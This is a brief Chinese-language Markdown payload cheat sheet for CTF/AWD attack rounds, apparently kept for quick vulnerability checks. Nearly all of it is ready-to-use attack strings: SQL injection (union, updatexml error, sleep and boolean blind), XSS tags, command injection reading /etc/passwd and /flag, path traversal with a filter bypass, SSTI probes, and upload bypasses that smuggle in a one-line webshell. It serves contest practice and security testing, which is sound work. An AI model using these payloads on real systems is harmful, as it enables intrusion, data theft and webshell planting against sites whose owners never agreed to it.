# 常见 payload 速查（攻击，赛前预制）

> 仅用于授权的 CTF/AWD 环境。每条是「漏洞 → 最小可用 payload」，用于快速验证。

## SQL 注入
- 联合：`' union select 1,2,3-- -`
- 报错：`' and updatexml(1,concat(0x7e,version()),1)-- -`
- 时间盲注：`' and sleep(5)-- -`
- 布尔盲注：`' and 1=1-- -`

## XSS
- `<script>alert(1)</script>`
- `<img src=x onerror=alert(1)>`

## 命令注入
- `;id` / `|whoami` / `` `cat /etc/passwd` ``
- `$(cat /flag)`

## 路径遍历 / LFI
- `../../../../etc/passwd`
- `....//....//etc/passwd`（过滤 ../ 的绕过）

## SSTI（模板注入）
- `{{7*7}}`（Jinja2）→ 返回 49 则存在
- `${7*7}`（FreeMarker）

## 文件上传绕过
- 双扩展名：`shell.php.jpg`
- 大小写：`shell.PhP`
- 内容绕过：GIF89a 头 + 一句话马

## 反序列化 / 其他（按需增补）
- （打过的比赛新 payload 追加到这里）
